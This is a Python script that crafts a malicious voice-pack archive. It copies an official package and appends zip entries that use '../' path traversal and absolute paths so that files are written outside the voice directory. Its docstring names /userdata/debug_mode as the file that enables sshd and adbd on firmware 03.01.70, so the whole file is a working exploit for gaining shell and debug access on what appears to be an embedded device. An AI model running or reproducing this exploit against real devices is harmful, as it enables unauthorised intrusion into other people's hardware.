"""Build a voice pack: the official pack unchanged, plus entries that leave the voice directory.

  make_voice_probe.py OFFICIAL.pkg OUT.pkg ABSOLUTE_PATH[=TEXT] ...

Each target is added twice as the last entries: once as a relative climb
(`../` x12 + path) and once with the absolute spelling. Content defaults to "1\n".
The switch for sshd and adbd on 03.01.70 is /userdata/debug_mode.
"""
import hashlib, sys, zipfile

src, out, targets = sys.argv[1], sys.argv[2], sys.argv[3:]
if not targets:
    raise SystemExit("give at least one absolute target path")
EXTRA = []
for target in targets:
    path, _, text = target.partition("=")
    if not path.startswith("/userdata/"):
        raise SystemExit(f"refusing a target outside /userdata: {path}")
    data = (text + "\n").encode() if text else b"1\n"
    EXTRA.append(("../" * 12 + path.lstrip("/"), data))   # relative climb
    EXTRA.append((path, data))                             # absolute spelling
with zipfile.ZipFile(src) as zin, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zout:
    for info in zin.infolist():
        zout.writestr(info, zin.read(info), compress_type=zipfile.ZIP_DEFLATED)
    for name, data in EXTRA:
        zi = zipfile.ZipInfo(name)
        zi.filename = name                      # keep the name exactly as written
        zi.create_system = 3
        zi.external_attr = 0o100644 << 16
        zout.writestr(zi, data, compress_type=zipfile.ZIP_STORED)
with zipfile.ZipFile(out) as z:
    names = z.namelist()
print("entries", len(names), "last", names[-len(EXTRA):], "md5", hashlib.md5(open(out, "rb").read()).hexdigest())
